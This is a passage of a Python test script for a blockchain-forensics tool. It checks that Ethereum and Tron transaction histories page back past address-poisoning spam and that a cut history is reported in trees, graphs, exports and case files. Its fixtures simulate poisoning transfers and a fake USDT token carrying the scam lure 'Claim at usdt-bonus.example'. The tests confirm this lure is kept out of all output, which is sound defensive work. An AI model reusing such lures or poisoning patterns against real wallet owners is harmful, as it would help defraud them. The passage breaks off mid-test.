          all(c["contract"] is None for c in calls83) and len(calls83) == 5 and hist83b.complete
          and not hist83b.cut, f"{calls83} {hist83b}")
    check("poisoned, all-token read: zero-value and fake rows are returned and counted as dust (4,000)",
          hist83b.rows == 4030 and hist83b.dust == 4000
          and sum(1 for r in rows83b if r["contract"] == FAKE83) == 1500
          and sum(1 for r in rows83b if r["value"] == 0) == 2500, str(hist83b))

    # endless spam: every page a full page of fresh zero-value USDT rows below the cursor
    calls83c = []

    def endless83(address, chain="eth", limit=1000, sort="desc", *, contract=None, startblock=None, endblock=None):
        calls83c.append(endblock)
        top = 10_000_000 if endblock is None else endblock - 1
        return [tok83(top - i, LOOK83[i % 30], SEED83, 0, top - i) for i in range(limit)]
    es73.get_token_txs = endless83
    _, hist83c = chains._evm_token(SEED83, "eth", USDT83, 1000)
    check("endless token spam: 5 calls, cut with pages=5, rows=5000, dust=5000",
          len(calls83c) == 5 and hist83c.cut and not hist83c.complete
          and (hist83c.pages, hist83c.rows, hist83c.dust) == (5, 5000, 5000), f"{calls83c} {hist83c}")

    # busy token wallet: a full first page of transfers that count
    calls83d = []
    BUSY83 = [tok83(i, SEED83, PAYEES83[i % 30], 5, 9000 - i) for i in range(1000)]
    BUSY83 += [tok83(2000 + i, PAYEES83[i % 30], SEED83, 0.5, 100 + i) for i in range(500)]
    es73.get_token_txs = server83(BUSY83, calls83d)
    _, hist83d = chains._evm_token(SEED83, "eth", USDT83, 1000)
    check("busy token wallet: one call, not cut", len(calls83d) == 1 and not hist83d.cut
          and hist83d.dust == 0 and hist83d.rows == 1000, f"{calls83d} {hist83d}")
    del calls83d[:]
    es73.get_token_txs = server83([tok83(i, PAYEES83[i % 30], SEED83, 0.5, 9000 - i) for i in range(1000)]
                                  + [tok83(3000 + i, SEED83, PAYEES83[0], 5, 100 + i) for i in range(5)], calls83d)
    _, hist83e = chains._evm_token(SEED83, "eth", USDT83, 1000)
    check("a full page of USDT under 1 unit received is dust: page 2 is read",
          len(calls83d) == 2 and hist83e.dust == 1000 and hist83e.complete, f"{calls83d} {hist83e}")
    del calls83d[:]
    UNK83 = "0x" + "0c" * 20
    es73.get_token_txs = server83([tok83(i, PAYEES83[i % 30], SEED83, 0.001, 9000 - i, contract=UNK83,
                                         symbol="ZRX2", name="Some Token", dec=18) for i in range(1000)], calls83d)
    _, hist83f = chains._evm_token(SEED83, "eth", None, 1000)
    check("any positive amount of an unknown, unflagged token counts (threshold 0): one call",
          len(calls83d) == 1 and hist83f.dust == 0, f"{calls83d} {hist83f}")

    # an old stub without keywords serving a short all-token page
    es73.get_token_txs = lambda address, chain="eth", limit=1000: POISON83[:3]
    rows83g, hist83g = chains._evm_token(SEED83, "eth", None, 1000)
    check("an old stub (address, chain, limit) still serves a short all-token read: complete",
          len(rows83g) == 3 and hist83g.complete and hist83g.pages == 1 and not hist83g.cut, str(hist83g))
    es73.get_token_txs = lambda address, chain="eth", limit=1000, **kw: [
        t for t in POISON83[:3] + POISON83[-2:] if not kw.get("contract") or t["contractAddress"] == kw["contract"]]
    rows83h, _ = chains._evm_token(SEED83, "eth", USDT83, 1000)
    check("a fetcher row of another token is still dropped from a one-token read",
          len(rows83h) == 3 and all(r["contract"] == USDT83 for r in rows83h))
finally:
    (es73.get_token_txs, chains.USE_STORE, chains.HISTORY_PAGES) = saved83

section("84. ERC-20 histories are stored with their History under the asset key; extended, --offline, --fresh (add-erc20-history-paging 2.1)")
real84 = store.DB_PATH
saved84 = (es73.get_token_txs, es73.get_txs, es73.get_internal_txs, chains.USE_STORE, chains.OFFLINE,
           chains.FORCE_FRESH, chains.HISTORY_PAGES, prices73.native_price, dict(chains._READS))
store.DB_PATH = Path60(tempfile.mkdtemp(prefix="cr84-")) / "transfers.sqlite"
SEED84 = "0x" + "e4" * 20
USDT84 = assets83.resolve_asset("usdt", "eth")
try:
    chains.USE_STORE, chains.OFFLINE, chains.FORCE_FRESH, chains.HISTORY_PAGES = True, False, False, 5
    chains._READS.clear()
    prices73.native_price = lambda chain: None
    # a native record of the same address first: it must not be touched by token reads
    es73.get_txs = server75([raw73(i, "0x" + "e5" * 20, SEED84, 3 * WEI73, 50 + i) for i in range(3)], [])
    es73.get_internal_txs = no_internal73
    chains.transfers(SEED84, "eth", limit=1000)
    native84 = store.history("eth", SEED84, "")

    # 30 real USDT payouts (blocks 100-129) under 6000 zero-value USDT rows (blocks 200-6199)
    HIST84 = [tok83(i, SEED84, PAYEES83[i], 10_000, 100 + i) for i in range(30)]
    HIST84 += [tok83(10_000 + i, LOOK83[i % 30], SEED84, 0, 200 + i) for i in range(6000)]
    calls84 = []
    es73.get_token_txs = server83(HIST84, calls84)
    first84 = chains.transfers(SEED84, "eth", limit=1000, asset=USDT84)
    rec84 = store.history("eth", SEED84, USDT83)
    check("token read: five pages, cut, its History stored under the contract key",
          len(calls84) == 5 and rec84 and rec84["cut"] and rec84["pages"] == 5
          and rec84["newest_block"] == 6199 and rec84["dust"] == rec84["rows"] == len(first84), f"{rec84}")
    check("history_cut answers the token key from this process's read",
          (chains._READS.get(("eth", SEED84, USDT83)) or {}).get("pages") == 5
          and (chains.history_cut(SEED84, "eth", USDT83.upper().replace("0X", "0x")) or {}).get("cut"))

    # offline after the cut read, record aged: same rows, same cut, zero calls (from the store)
    es73.get_token_txs = es73.get_txs = es73.get_internal_txs = dead75
    age75(2 * 86400)
    chains._READS.clear()
    chains.OFFLINE = True
    off84 = chains.transfers(SEED84, "eth", limit=1000, asset=USDT84)
    cut84 = chains.history_cut(SEED84, "eth", USDT83)
    check("--offline: same token rows and the same cut, no request",
          len(off84) == len(first84) and cut84 and (cut84["pages"], cut84["rows"]) == (5, len(first84)), str(cut84))
    chains.OFFLINE = False

    # aged record: only blocks from the stored newest one on are read; stored rows kept
    NEW84 = [tok83(20_000 + i, "0x" + "e6" * 20, SEED84, 7, 7000 + i) for i in range(3)]
    calls84b = []
    es73.get_token_txs = server83(HIST84 + NEW84, calls84b)
    ext84 = chains.transfers(SEED84, "eth", limit=1000, asset=USDT84)
    rec84b = store.history("eth", SEED84, USDT83)
    check("aged token record: first call startblock = newest block, contractaddress kept",
          calls84b and calls84b[0]["startblock"] == 6199 and calls84b[0]["contract"] == USDT83
          and len(calls84b) == 1, str(calls84b))
    hashes84 = {r["hash"] for r in ext84}
    check("aged token record: old and new rows; the record keeps its cut start, newest block moves up",
          all(t["hash"] in hashes84 for t in NEW84) and len(ext84) == len(first84) + 3
          and rec84b["cut"] and rec84b["pages"] == 5 and rec84b["newest_block"] == 7002
          and rec84b["oldest_block"] == rec84["oldest_block"] and rec84b["dust"] == len(first84), str(rec84b))

    # --fresh: read from the top, no startblock
    calls84c = []
    es73.get_token_txs = server83(HIST84 + NEW84, calls84c)
    chains.FORCE_FRESH = True
    chains.transfers(SEED84, "eth", limit=1000, asset=USDT84)
    chains.FORCE_FRESH = False
    check("FORCE_FRESH: the first token call has no startblock", calls84c and calls84c[0]["startblock"] is None
          and calls84c[0]["endblock"] is None and len(calls84c) == 5, str(calls84c[:2]))
    check("the native record of the same address is untouched (only aged by the test); no native cut",
          {k: v for k, v in store.history("eth", SEED84, "").items() if k != "fetched_at"}
          == {k: v for k, v in native84.items() if k != "fetched_at"} and chains.history_cut(SEED84, "eth") is None
          and chains.history_cut(SEED84, "eth", "*") is None, f"{native84}")
finally:
    store.DB_PATH = real84
    (es73.get_token_txs, es73.get_txs, es73.get_internal_txs, chains.USE_STORE, chains.OFFLINE,
     chains.FORCE_FRESH, chains.HISTORY_PAGES, prices73.native_price, reads84) = saved84
    chains._READS.clear(); chains._READS.update(reads84)

section("85. Token holdings read through transfers(asset=*); `tokens` says when they come from a cut history (add-erc20-history-paging 2.2)")
real85 = store.DB_PATH
saved85 = (es73.get_token_txs, chains.USE_STORE, chains.OFFLINE, chains.FORCE_FRESH, chains.HISTORY_PAGES,
           prices73.token_price, dict(chains._READS))
store.DB_PATH = Path60(tempfile.mkdtemp(prefix="cr85-")) / "transfers.sqlite"
SEED85 = "0x" + "e7" * 20
try:
    chains.USE_STORE, chains.OFFLINE, chains.FORCE_FRESH, chains.HISTORY_PAGES = True, False, False, 5
    chains._READS.clear()
    prices73.token_price = lambda contract, chain="eth", symbol="": 1.0 if contract == USDT83 else None
    # uncut: 100 + 100 USDT in, 30 out, and a fake "USDT" — same holdings as computed by hand
    SMALL85 = [tok83(1, PAYEES83[0], SEED85, 100, 100), tok83(2, PAYEES83[1], SEED85, 100, 101),
               tok83(3, SEED85, PAYEES83[2], 30, 102),
               tok83(4, LOOK83[0], SEED85, 5000, 103, contract=FAKE83, symbol="USDT", name="Tether USD")]
    calls85 = []
    es73.get_token_txs = server83(SMALL85, calls85)
    h85 = chains.token_holdings(SEED85, "eth")
    by85 = {h["contract"]: h for h in h85}
    check("uncut history: holdings as before (170 USDT, the fake one marked spam), one call, no contractaddress",
          abs(by85[USDT83]["net"] - 170) < 1e-9 and by85[USDT83]["txs"] == 3 and not by85[USDT83]["spam"]
          and by85[FAKE83]["spam"] and len(calls85) == 1 and calls85[0]["contract"] is None, f"{h85} {calls85}")
    es73.get_token_txs = dead75
    check("holdings are served from the store on a repeat (no request)",
          [(h["contract"], h["net"]) for h in chains.token_holdings(SEED85, "eth")]
          == [(h["contract"], h["net"]) for h in h85])
    out85 = " ".join(CliRunner().invoke(cli39.app, ["tokens", SEED85, "--chain", "eth"]).output.split())
    check("`tokens` on an uncut history: no cut line", "history cut" not in out85 and "USDT" in out85, out85)

    # cut: 50 USDT on top, then 6000 zero-value USDT rows, 1000 USDT far below the cap
    SEED85b = "0x" + "e8" * 20
    CUT85 = [tok83(9, PAYEES83[3], SEED85b, 50, 9000), tok83(8, PAYEES83[4], SEED85b, 1000, 100)]
    CUT85 += [tok83(10_000 + i, LOOK83[i % 30], SEED85b, 0, 200 + i) for i in range(6000)]
    calls85b = []
    es73.get_token_txs = server83(CUT85, calls85b)
    run85 = CliRunner().invoke(cli39.app, ["tokens", SEED85b, "--chain", "eth"])
    out85b = " ".join(run85.output.split())
    check("cut all-token history: five calls, the store record and history_cut(*) say cut",
          len(calls85b) == 5 and (chains.history_cut(SEED85b, "eth", "*") or {}).get("pages") == 5
          and store.history("eth", SEED85b, "*")["cut"], f"{calls85b[:2]}")
    check("`tokens` on a cut history prints the cut line next to the holdings read",
          run85.exit_code == 0 and "history cut: read 5 pages" in out85b and "raise --history-pages" in out85b
          and "50.0000" in out85b and "1000.0000" not in out85b, out85b)
finally:
    store.DB_PATH = real85
    (es73.get_token_txs, chains.USE_STORE, chains.OFFLINE, chains.FORCE_FRESH, chains.HISTORY_PAGES,
     prices73.token_price, reads85) = saved85
    chains._READS.clear(); chains._READS.update(reads85)

section("86. A cut token history is said in the tree, graph, exports and case file, in token words (add-erc20-history-paging 3.1)")
SEED86 = "0x" + "e9" * 20
LINK86 = "Claim at usdt-bonus.example"
dir86 = Path(tempfile.mkdtemp(prefix="cr86-"))
saved86 = (es73.get_token_txs, es73.get_txs, es73.get_internal_txs, chains.USE_STORE, chains.OFFLINE,
           chains.FORCE_FRESH, chains.HISTORY_PAGES, prices73.native_price, prices73.token_price, dict(chains._READS),
           chains.balance, assess78.assess, freeze78.check, freeze78.stored)
USDT86 = assets83.resolve_asset("usdt", "eth")


def endless86(address, chain="eth", limit=1000, sort="desc", *, contract=None, startblock=None, endblock=None):
    """Full pages of fresh zero-value USDT rows for SEED86; an all-token read also gets a fake
    token with a link as its symbol — that one must never show anywhere."""
    if address.lower() != SEED86:
        return []
    top = 10_000_000 if endblock is None else endblock - 1
    rows = [dict(tok83(top - i, LOOK83[i % 30], SEED86, 0, top - i), timeStamp="1740200000")
            for i in range(limit)]
    if contract is None:
        rows.append(tok83(top - limit, SEED86, LOOK83[0], 10_000, top - limit,
                          contract=FAKE83, symbol=LINK86, name=LINK86))
    return rows


try:
    chains.USE_STORE, chains.OFFLINE, chains.FORCE_FRESH, chains.HISTORY_PAGES = False, False, False, 5
    prices73.native_price = lambda chain: None
    prices73.token_price = lambda *a, **k: None
    chains.balance = lambda address, chain="eth": 0.0
    assess78.assess = lambda *a, **k: {"assessment": "fixture", "risk": 0, "confidence": "low"}
    freeze78.check = lambda *a, **k: []
    freeze78.stored = lambda *a, **k: []
    chains._READS.clear()
    es73.get_txs = es73.get_internal_txs = no_internal73
    es73.get_token_txs = endless86

    c86 = Console77(record=True, width=400, file=io.StringIO())
    c86.print(trace73.build_tree(SEED86, "eth", 1, 3, USDT86))
    t86 = " ".join(c86.export_text().split())
    note86 = "history cut: read 5 pages (5000 token transfers, 5000 of them dust or fake tokens) back to 2025-02-22"
    check("trace --asset usdt: the tree says the token history was cut, in token words",
          note86 in t86 and "raise --history-pages" in t86, t86[:400])
    g86 = trace73.build_graph(SEED86, "eth", 1, 3, USDT86)
    root86 = next(n for n in g86["nodes"] if n["root"])
    cut86 = root86.get("history_cut") or {}
    check("graph node: history_cut with pages 5, rows 5000, dust 5000, token, the note",
          (cut86.get("pages"), cut86.get("rows"), cut86.get("dust"), cut86.get("token")) == (5, 5000, 5000, True)
          and cut86.get("note", "").startswith(note86), str(cut86))
    check("graph: the top-level history_cut lists it",
          [c["address"] for c in g86["history_cut"]] == [SEED86], str(g86["history_cut"]))
    gexf86 = export77.render(g86, "eth", "gexf")
    g86["edges"].append({"from": SEED86, "to": LOOK83[0], "value": 1, "tx": 1, "usd": None})
    csv86 = export77.render(g86, "eth", "csv")
    attr86 = "5 pages, 5000 token transfers, 5000 dust or fake, back to 2025-02-22"
    check("GEXF and CSV carry the token cut attribute", attr86 in gexf86 and attr86 in csv86, csv86[:300])

    chains._READS.clear()
    p86 = report78.generate(SEED86, "eth", 1, 3, dir86, USDT86)
    js86 = json78.loads(p86["json"].read_text(encoding="utf-8"))
    md86 = p86["md"].read_text(encoding="utf-8")
    html86 = p86["html"].read_text(encoding="utf-8")
    line86 = "5 pages, 5000 token transfers, 5000 of them dust or fake tokens, back to 2025-02-22"
    check("report --asset usdt: JSON, MD and HTML list the cut token history",
          [c.get("address") for c in js86.get("history_cut") or []] == [SEED86]
          and line86 in md86 and "## History cut" in md86 and line86 in html86, str(js86.get("history_cut")))

    every86 = " ".join([t86, json78.dumps(g86), gexf86, csv86, json78.dumps(js86.get("history_cut")), md86, html86])
    check("the fake token's link symbol is in none of them", "usdt-bonus" not in every86 and LINK86 not in every86)
    rows86, hist86 = chains._evm_token(SEED86, "eth", None, 1000)
    check("all-token read of the same spam: the fake token is a row and counts as dust",
          hist86.cut and sum(1 for r in rows86 if r["contract"] == FAKE83) == 5 and hist86.dust == hist86.rows,
          str(hist86))
    check("native cut wording is unchanged",
          chains.cut_note({"pages": 5, "rows": 5000, "dust": 5000, "oldest_date": "2025-02-22"})
          == "history cut: read 5 pages (5000 transactions, 5000 of them dust) back to 2025-02-22"
          " — older transfers not read; raise --history-pages")
finally:
    (es73.get_token_txs, es73.get_txs, es73.get_internal_txs, chains.USE_STORE, chains.OFFLINE,
     chains.FORCE_FRESH, chains.HISTORY_PAGES, prices73.native_price, prices73.token_price, reads86,
     chains.balance, assess78.assess, freeze78.check, freeze78.stored) = saved86
    chains._READS.clear(); chains._READS.update(reads86)

# ---------------------------------------------------------------- TRC-20 paging
section("87. TronGrid TRC-20 requests: one page, the contract filter in base58 (add-trc20-history-paging 1.1)")
from chainrecon.fetchers import tron as tron87
USDT87 = "TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t"
calls87 = []
def get87(path, params=None, timeout=30):
    calls87.append((path, dict(params or {})))
    return {"data": [
        {"type": "Transfer", "from": "TA", "to": "TB", "value": "2500000", "block_timestamp": 5000,
         "transaction_id": "t1", "token_info": {"symbol": "USDT", "decimals": 6, "address": USDT87}},
        {"type": "Approval", "from": "TB", "to": "TA", "value": str(2 ** 256 - 1), "block_timestamp": 4000,
         "transaction_id": "t2", "token_info": {"symbol": "USDT", "decimals": 6, "address": USDT87}}],
        "meta": {"fingerprint": "fp2"}}
saved87 = tron87._get
tron87._get = get87
try:
    items87, fp87 = tron87.token_page("TVictim")
    check("all-token request: today's first-request parameters, cursor returned",
          calls87[-1] == ("/v1/accounts/TVictim/transactions/trc20", {"limit": 200}) and fp87 == "fp2"
          and len(items87) == 2, str(calls87[-1]))
    tron87.token_page("TVictim", contract=USDT87, fingerprint="fp2")
    check("one-token request carries contract_address in its base58 case, and the cursor",
          calls87[-1][1] == {"limit": 200, "contract_address": USDT87, "fingerprint": "fp2"}, str(calls87[-1]))
    rows87 = [tron87.trc20_row(t) for t in items87]
    check("trc20_row: a transfer is a row (contract lower-cased), an Approval is None",
          rows87[0] == {"from": "TA", "to": "TB", "value": 2.5, "timestamp": 5, "hash": "t1",
                        "symbol": "USDT", "name": "", "contract": USDT87.lower()} and rows87[1] is None,
          str(rows87))
finally:
    tron87._get = saved87

section("88. TRC-20 histories page back past poisoning spam; what counts; the cap (add-trc20-history-paging 1.2)")
VICTIM88 = "TFnRntZX6WYTrcWhatJJ7EgMXoNcE1doqb"
LOOK88 = "TAuaRAcfefpiwgrFAYNy7otjZytVE1doqb"
FAKE88 = "TFakeUsdtTokenContractXXXXXXXXXXXX"
DEST88 = [f"TDest{i:029d}" for i in range(30)]
def item88(i, frm, to, raw, contract, symbol="USDT"):
    return {"type": "Transfer", "from": frm, "to": to, "value": str(raw),
            "block_timestamp": (2_000_000 - i) * 1000, "transaction_id": f"h{i}",
            "token_info": {"symbol": symbol, "decimals": 6, "address": contract, "name": "Tether USD"}}
def poisoned88():
    out = []
    for i in range(3000):                     # newest first: the spam came after the theft
        if i % 3 == 2:
            out.append(item88(i, LOOK88, VICTIM88, 1_000_000, FAKE88))             # fake "USDT"
        elif i % 2:
            out.append(item88(i, VICTIM88, LOOK88, 0, USDT87))                      # transferFrom(victim, look, 0)
        else:
            out.append(item88(i, LOOK88, VICTIM88, 10_000, USDT87))                 # 0.01 USDT dust
    out += [item88(3000 + i, VICTIM88, DEST88[i], 10_000 * 10 ** 6, USDT87) for i in range(30)]
    return out
def serve88(source):
    def get(path, params=None, timeout=30):
        p = dict(params or {})
        calls87.append((path, p))
        rows = source(p)
        start = int(p.get("fingerprint") or 0)
        page = rows[start:start + p.get("limit", 200)]
        return {"data": page, "meta": {"fingerprint": str(start + len(page))} if page else {}}
    return get
POIS88 = poisoned88()
def filtered88(p):
    c = p.get("contract_address")
    return [t for t in POIS88 if not c or t["token_info"]["address"] == c]
saved88 = (tron87._get, chains.HISTORY_PAGES)
try:
    chains.HISTORY_PAGES = 5
    tron87._get = serve88(filtered88)
    calls87.clear()
    rows88, hist88 = chains._tron_token(VICTIM88, USDT87, 1000)
    out88 = {r["to"] for r in rows88 if r["from"] == VICTIM88 and r["value"] > 0}
    check("poisoned USDT on Tron: every request names the base58 contract, the 30 recipients are read, not cut",
          all(c[1].get("contract_address") == USDT87 for c in calls87) and out88 == set(DEST88)
          and not hist88.cut and hist88.complete and len(calls87) == 11,
          f"{len(calls87)} requests, {len(out88)} recipients, {hist88}")
    check("zero-value sends in the victim's name and 0.01 USDT do not count",
          hist88.dust == 2000 and hist88.rows == 2030, str(hist88))
    calls87.clear()
    all88, ahist88 = chains._tron_token(VICTIM88, None, 1000)
    check("all-token read: no contract_address, today's first request; fake and zero-value rows returned as dust",
          calls87[0][1] == {"limit": 200} and sum(1 for r in all88 if r["contract"] == FAKE88.lower()) == 1000
          and ahist88.dust == 3000 and not ahist88.cut, f"{calls87[0]} {ahist88}")
    # a server that ignores contract_address: the one-token read still keeps USDT only
    tron87._get = serve88(lambda p: POIS88)
    one88, _ = chains._tron_token(VICTIM88, USDT87, 1000)
    check("a reply with other tokens is filtered again", all(r["contract"] == USDT87.lower() for r in one88))

    def endless88(p):                          # every request: 200 fresh zero-value rows
        start = int(p.get("fingerprint") or 0)
        return [None] * start + [item88(start + j, VICTIM88, LOOK88, 0, USDT87) for j in range(200)]
    tron87._get = serve88(endless88)
    calls87.clear()
    erows88, ehist88 = chains._tron_token(VICTIM88, USDT87, 1000)
    check("endless zero-value spam: 25 requests, cut 5 pages / 5000 rows / 5000 dust",
          len(calls87) == 25 and ehist88.cut and not ehist88.complete
          and (ehist88.pages, ehist88.rows, ehist88.dust) == (5, 5000, 5000) and ehist88.oldest_block is None,
          f"{len(calls87)} {ehist88}")

    busy88 = [item88(i, LOOK88, VICTIM88, 50 * 10 ** 6, USDT87) for i in range(3000)]
    tron87._get = serve88(lambda p: busy88)
    calls87.clear()
    brows88, bhist88 = chains._tron_token(VICTIM88, USDT87, 1000)
    check("busy Tron wallet: 1000 counting rows in 5 requests, not cut",
          len(calls87) == 5 and len(brows88) == 1000 and not bhist88.cut and bhist88.pages == 1,
          f"{len(calls87)} {bhist88}")
finally:
    tron87._get, chains.HISTORY_PAGES = saved88

section("89. A cut TRC-20 history is stored, read offline and said in the tree, graph, case file and `tokens` (add-trc20-history-paging 2.1)")
real89 = store.DB_PATH
store.DB_PATH = Path60(tempfile.mkdtemp(prefix="cr89-")) / "transfers.sqlite"
dir89 = Path(tempfile.mkdtemp(prefix="cr89r-"))
saved89 = (tron87._get, chains.USE_STORE, chains.OFFLINE, chains.FORCE_FRESH, chains.HISTORY_PAGES,
           prices73.native_price, prices73.token_price, dict(chains._READS),
           chains.balance, assess78.assess, freeze78.check, freeze78.stored)
USDT89 = assets83.resolve_asset("usdt", "tron")
LINK89 = "Claim at usdt-bonus.example"
def endless89(p):
    """Full requests of fresh zero-value USDT rows for VICTIM88, dated 2025-02-22; an
    all-token read also gets a fake token with a link as its name and symbol."""
    start = int(p.get("fingerprint") or 0)
    out = [None] * start
    for j in range(200):
        t = item88(start + j, VICTIM88, LOOK88, 0, USDT87)
        t["block_timestamp"] = 1740200000 * 1000
        if not p.get("contract_address") and j == 0:
            t = item88(start, VICTIM88, LOOK88, 10 ** 6, FAKE88, symbol=LINK89)
            t["token_info"]["name"] = LINK89
            t["block_timestamp"] = 1740200000 * 1000
        out.append(t)
    return out
def tron_only89(get):
    def g(path, params=None, timeout=30):
        if "/transactions/trc20" not in path or VICTIM88 not in path:
            return {"data": []}
        return get(path, params, timeout)
    return g
try:
    chains.USE_STORE, chains.OFFLINE, chains.FORCE_FRESH, chains.HISTORY_PAGES = True, False, False, 5
    chains._READS.clear()
    prices73.native_price = lambda chain: None
    prices73.token_price = lambda *a, **k: None
    chains.balance = lambda address, chain="eth": 0.0
    assess78.assess = lambda *a, **k: {"assessment": "fixture", "risk": 0, "confidence": "low"}
    freeze78.check = lambda *a, **k: []
    freeze78.stored = lambda *a, **k: []
    tron87._get = tron_only89(serve88(endless89))
    calls87.clear()
    first89 = chains.transfers(VICTIM88, "tron", limit=1000, asset=USDT89)
    key89 = USDT87.lower()
    rec89 = store.history("tron", VICTIM88, key89)
    check("TRC-20 read: 25 requests, cut, its History stored under the contract key (no blocks)",
          len(calls87) == 25 and rec89 and rec89["cut"] and (rec89["pages"], rec89["rows"], rec89["dust"])
          == (5, 5000, 5000) and rec89["newest_block"] is None and not rec89["complete"], str(rec89))
    check("history_cut answers the Tron token key from this process's read",
          (chains.history_cut(VICTIM88, "tron", key89) or {}).get("pages") == 5
          and chains.history_cut(VICTIM88, "tron", "") is None)

    tron87._get = dead75
    chains._READS.clear()
    chains.OFFLINE = True
    off89 = chains.transfers(VICTIM88, "tron", limit=1000, asset=USDT89)
    c89 = Console77(record=True, width=400, file=io.StringIO())
    c89.print(trace73.build_tree(VICTIM88, "tron", 1, 3, USDT89))
    t89 = " ".join(c89.export_text().split())
    note89 = "history cut: read 5 pages (5000 token transfers, 5000 of them dust or fake tokens) back to 2025-02-22"
    check("--offline: same rows, the same cut in the tree, no request",
          len(off89) == len(first89) == 5000 and note89 in t89 and "raise --history-pages" in t89, t89[:300])
    chains.OFFLINE = False

    chains.USE_STORE = False
    chains._READS.clear()
    tron87._get = tron_only89(serve88(endless89))
    g89 = trace73.build_graph(VICTIM88, "tron", 1, 3, USDT89)
    cut89 = next(n for n in g89["nodes"] if n["root"]).get("history_cut") or {}
    check("graph node and top level carry the TRC-20 cut",
          (cut89.get("pages"), cut89.get("rows"), cut89.get("dust"), cut89.get("token")) == (5, 5000, 5000, True)
          and [c["address"] for c in g89["history_cut"]] == [VICTIM88], str(cut89))
    chains._READS.clear()
    p89 = report78.generate(VICTIM88, "tron", 1, 3, dir89, USDT89)
    js89 = json78.loads(p89["json"].read_text(encoding="utf-8"))
    md89 = p89["md"].read_text(encoding="utf-8")
    check("report --chain tron --asset usdt lists the cut TRC-20 history",
          [c.get("address") for c in js89.get("history_cut") or []] == [VICTIM88]
          and "5 pages, 5000 token transfers, 5000 of them dust or fake tokens, back to 2025-02-22" in md89,
          str(js89.get("history_cut")))

    chains.USE_STORE = True
    chains._READS.clear()
    calls87.clear()
    run89 = CliRunner().invoke(cli39.app, ["tokens", VICTIM88, "--chain", "tron"])
    out89 = " ".join(run89.output.split())
    check("`tokens` on a cut Tron history: all-token read without contract_address, the cut line",
          run89.exit_code == 0 and "history cut: read 5 pages" in out89
          and all("contract_address" not in c[1] for c in calls87), out89[:300])
    every89 = " ".join([t89, json78.dumps(g89), json78.dumps(js89.get("history_cut")), md89, out89])
    check("the fake token's link text is in none of them", "usdt-bonus" not in every89)

    chains.FORCE_FRESH = True
    calls87.clear()
    chains.transfers(VICTIM88, "tron", limit=1000, asset=USDT89)
    check("--fresh re-reads the TRC-20 history from the top", len(calls87) == 25 and "fingerprint" not in calls87[0][1])
    chains.FORCE_FRESH = False
finally:
    store.DB_PATH = real89
    (tron87._get, chains.USE_STORE, chains.OFFLINE, chains.FORCE_FRESH, chains.HISTORY_PAGES,
     prices73.native_price, prices73.token_price, reads89,
     chains.balance, assess78.assess, freeze78.check, freeze78.stored) = saved89
    chains._READS.clear(); chains._READS.update(reads89)

# ---------------------------------------------------------------- native TRX paging
section("90. TronGrid native requests: one page, today's first request; trx_row (add-trx-history-paging 1.1)")
def hex90(n):
    return "41" + f"{n:040x}"
def tx90(i, frm, to, sun, kind="TransferContract", txid=None):
    return {"txID": txid if txid is not None else f"x{i}", "block_timestamp": (3_000_000 - i) * 1000,
            "raw_data": {"contract": [{"type": kind, "parameter": {"value": {
                "owner_address": frm, "to_address": to, "amount": sun}}}]}}
A90, B90 = hex90(1), hex90(2)
calls90 = []
def get90(path, params=None, timeout=30):
    calls90.append((path, dict(params or {})))
    return {"data": [tx90(0, A90, B90, 2_500_000), tx90(1, A90, B90, 0, "TriggerSmartContract"),
                     tx90(2, A90, B90, 0)], "meta": {"fingerprint": "fp2"}}
saved90 = tron87._get
tron87._get = get90
try:
    items90, fp90 = tron87.native_page("TVictim")
    check("first native request: today's parameters, cursor returned",
          calls90[-1] == ("/v1/accounts/TVictim/transactions", {"limit": 200}) and fp90 == "fp2"
          and len(items90) == 3, str(calls90[-1]))
    tron87.native_page("TVictim", fingerprint="fp2")
    check("a later request carries the cursor", calls90[-1][1] == {"limit": 200, "fingerprint": "fp2"})
    r90 = [tron87.trx_row(t) for t in items90]
    check("trx_row: a TRX transfer in base58, None for a contract call and a zero amount",
          r90[0] == {"from": tron87.hex_to_base58(A90), "to": tron87.hex_to_base58(B90), "value": 2.5,
                     "timestamp": 3_000_000, "hash": "x0", "symbol": "TRX"}
          and r90[1] is None and r90[2] is None and tron87.trx_row({}) is None, str(r90))
    calls90.clear()
    old90 = tron87.transfers("TVictim", 10, oldest=True)
    check("transfers(oldest=True) unchanged: one ascending request, TRX rows only",
          calls90[0][1] == {"limit": 10, "order_by": "block_timestamp,asc"} and len(old90) == 1, str(calls90))
finally:
    tron87._get = saved90

section("91. Native TRX histories page back past contract calls and dust; what counts; the cap (add-trx-history-paging 1.2)")
VH91, LH91 = hex90(0xA11CE), hex90(0xBAD)
VICTIM91, LOOK91 = tron87.hex_to_base58(VH91), tron87.hex_to_base58(LH91)
DH91 = [hex90(0xD000 + i) for i in range(30)]
DEST91 = {tron87.hex_to_base58(h) for h in DH91}
def poisoned91():
    out = []
    for i in range(3000):                     # newest first: USDT calls and dust after the theft
        if i % 3 == 2:
            out.append(tx90(i, LH91, VH91, 1))                                  # 0.000001 TRX dust
        else:
            out.append(tx90(i, VH91, LH91, 0, "TriggerSmartContract"))           # a USDT call
    out += [tx90(3000 + i, VH91, DH91[i], 1000 * 10 ** 6) for i in range(30)]
    return out
def serve91(source):
    def get(path, params=None, timeout=30):
        p = dict(params or {})
        calls90.append((path, p))
        items = source(p)
        start = int(p.get("fingerprint") or 0)
        page = items[start:start + p.get("limit", 200)]
        return {"data": page, "meta": {"fingerprint": str(start + len(page))} if page else {}}
    return get
POIS91 = poisoned91()
saved91 = (tron87._get, chains.HISTORY_PAGES)
try:
    chains.HISTORY_PAGES = 5
    tron87._get = serve91(lambda p: POIS91)
    calls90.clear()
    rows91, hist91 = chains._tron_native(VICTIM91, 1000)
    out91 = {r["to"] for r in rows91 if r["from"] == VICTIM91}
    check("USDT-heavy wallet with dust: 16 requests, the 30 TRX recipients read, not cut",
          len(calls90) == 16 and out91 == DEST91 and not hist91.cut and hist91.complete,
          f"{len(calls90)} requests, {len(out91)} recipients, {hist91}")
    check("dust is returned but does not count; the numbers are TronGrid transactions",
          len(rows91) == 1030 and (hist91.rows, hist91.dust, hist91.calls) == (3030, 3000, 2000)
          and sum(1 for r in rows91 if r["value"] < 1) == 1000, str(hist91))

    def endless91(p):                          # every request: 200 fresh contract calls
        start = int(p.get("fingerprint") or 0)
        return [None] * start + [tx90(start + j, VH91, LH91, 0, "TriggerSmartContract") for j in range(200)]
    tron87._get = serve91(endless91)
    calls90.clear()
    erows91, ehist91 = chains._tron_native(VICTIM91, 1000)
    check("endless contract calls: 25 requests, cut 5 pages / 5000 / 5000, calls 5000, no rows",
